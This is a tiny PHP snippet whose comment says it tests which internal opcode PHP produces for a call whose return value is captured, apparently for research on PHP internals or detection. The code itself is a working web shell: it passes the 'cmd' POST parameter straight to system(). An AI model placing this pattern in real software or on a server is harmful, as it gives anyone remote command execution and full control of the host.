<?php
// Capture return value — see if this forces DO_FCALL instead of DO_ICALL
$cmd = $_POST['cmd'];
$out = system($cmd);
